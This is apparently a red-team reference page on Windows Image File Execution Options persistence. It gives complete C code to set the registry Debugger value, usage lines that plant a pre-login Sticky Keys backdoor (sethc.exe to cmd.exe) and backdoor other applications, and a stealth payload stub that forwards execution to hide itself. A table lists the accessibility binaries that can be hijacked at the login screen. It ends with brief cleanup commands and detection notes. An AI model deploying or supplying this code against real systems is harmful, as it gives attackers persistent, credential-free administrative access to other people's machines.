# Image File Execution Options (IFEO) Persistence

## Overview

Image File Execution Options allows setting a "Debugger" value for any executable. When Windows launches that executable, it instead runs the Debugger binary, passing the original executable path as the first argument.

- **MITRE ATT&CK**: T1546.012
- **Privilege**: Administrator (HKLM write required)
- **Trigger**: When the target executable is launched
- **Classic use case**: Accessibility tool hijacking (sethc.exe, utilman.exe) for pre-login backdoors via RDP/physical access

## Registry Path

```
HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\<target.exe>
    Debugger = "C:\path\to\payload.exe"
```

**Note**: Windows passes the original target path as an argument to the Debugger binary. Your payload receives it as `argv[1]`. If you want to also run the original program, you must forward execution to it.

## Pre-login Accessibility Targets (No credentials needed at login screen)

| Target EXE | Accessibility Feature | Access Method |
|------------|----------------------|---------------|
| `sethc.exe` | Sticky Keys | Press Shift 5 times at login screen |
| `utilman.exe` | Utility Manager | Win+U at login screen |
| `osk.exe` | On-Screen Keyboard | Win+U → Ease of Access |
| `narrator.exe` | Narrator | Win+U → Narrator |
| `Magnify.exe` | Magnifier | Win+U → Magnifier |

## Complete C Implementation

```c
#include <Windows.h>
#include <strsafe.h>
#include <shlwapi.h>
#include <stdio.h>

#pragma comment(lib, "Shlwapi.lib")
#pragma comment(lib, "Advapi32.lib")

#define IFEO_BASE_PATH      L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options"
#define DEBUGGER_VALUE_NAME L"Debugger"
#define MAX_SUBKEY_LEN      512
#define MAX_CMD_LEN         2048

static BOOL IsProcessElevated(void) {
    HANDLE hToken = NULL;
    TOKEN_ELEVATION Elevation = { 0 };
    DWORD dwLen = 0;
    BOOL bElevated = FALSE;
    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken);
    GetTokenInformation(hToken, TokenElevation, &Elevation, sizeof(TOKEN_ELEVATION), &dwLen);
    bElevated = Elevation.TokenIsElevated;
    if (hToken) CloseHandle(hToken);
    return bElevated;
}

// Set IFEO Debugger for a target executable
// pszTargetExe: just the filename, e.g. L"sethc.exe" or L"notepad.exe"
// pszDebuggerPath: full path to the payload, e.g. L"C:\\Windows\\System32\\cmd.exe"
BOOL SetIFEODebugger(IN LPCWSTR pszTargetExe, IN LPCWSTR pszDebuggerPath) {
    WCHAR   szSubKey[MAX_SUBKEY_LEN]    = { 0 };
    HKEY    hKey                        = NULL;
    DWORD   dwDisposition               = 0;
    DWORD   dwDataLength                = 0;
    LSTATUS STATUS                      = ERROR_SUCCESS;

    if (!IsProcessElevated()) {
        printf("[!] IFEO requires Administrator privileges\n");
        return FALSE;
    }

    // Build subkey: IFEO_BASE_PATH\target.exe
    StringCchPrintfW(szSubKey, MAX_SUBKEY_LEN, L"%s\\%s", IFEO_BASE_PATH, pszTargetExe);

    dwDataLength = (lstrlenW(pszDebuggerPath) + 1) * sizeof(WCHAR);

    STATUS = RegCreateKeyExW(HKEY_LOCAL_MACHINE, szSubKey, 0, NULL,
        REG_OPTION_NON_VOLATILE, KEY_SET_VALUE, NULL, &hKey, &dwDisposition);
    if (STATUS != ERROR_SUCCESS) {
        printf("[!] RegCreateKeyExW Failed: 0x%08X\n", STATUS);
        goto _END;
    }

    STATUS = RegSetValueExW(hKey, DEBUGGER_VALUE_NAME, 0, REG_SZ,
        (PBYTE)pszDebuggerPath, dwDataLength);
    if (STATUS != ERROR_SUCCESS)
        printf("[!] RegSetValueExW Failed: 0x%08X\n", STATUS);
    else
        printf("[+] IFEO set: %ws -> %ws\n", pszTargetExe, pszDebuggerPath);

_END:
    if (hKey) RegCloseKey(hKey);
    return (STATUS == ERROR_SUCCESS);
}

// Remove IFEO entry
BOOL RemoveIFEODebugger(IN LPCWSTR pszTargetExe) {
    WCHAR szSubKey[MAX_SUBKEY_LEN] = { 0 };
    StringCchPrintfW(szSubKey, MAX_SUBKEY_LEN, L"%s\\%s", IFEO_BASE_PATH, pszTargetExe);
    LSTATUS STATUS = RegDeleteKeyW(HKEY_LOCAL_MACHINE, szSubKey);
    return (STATUS == ERROR_SUCCESS || STATUS == ERROR_FILE_NOT_FOUND);
}
```

## Usage Examples

```c
// Pre-login backdoor via Sticky Keys (requires admin, triggers at login screen)
SetIFEODebugger(L"sethc.exe", L"C:\\Windows\\System32\\cmd.exe");

// Backdoor any user-launched application
SetIFEODebugger(L"notepad.exe", L"C:\\ProgramData\\agent.exe");

// Use a custom payload that also forwards to original binary
SetIFEODebugger(L"calc.exe", L"C:\\Users\\Public\\launcher.exe");
```

## Payload That Forwards Execution

When the Debugger fires, `argv[1]` contains the original target path. If you want to remain stealthy, forward execution:

```c
// In your payload's main():
// argv[1] = original target exe path (Windows passes it automatically)
int main(int argc, char* argv[]) {
    // Run your payload silently
    RunPayload();

    // Forward to original executable if provided
    if (argc >= 2) {
        STARTUPINFOA si = { sizeof(si) };
        PROCESS_INFORMATION pi = { 0 };
        CreateProcessA(argv[1], NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
        WaitForSingleObject(pi.hProcess, INFINITE);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
    return 0;
}
```

## Cleanup

```powershell
# Remove IFEO entry for sethc.exe
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /f

# Remove for notepad.exe
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\notepad.exe" /f
```

## Detection Notes

- Sysmon Event ID 13: Registry value set under IFEO path
- Windows Defender / EDR alerts on Debugger value set for accessibility tools
- Autoruns detects IFEO Debugger entries
- Process creation: suspicious parent-child relationships (sethc.exe spawning cmd.exe)
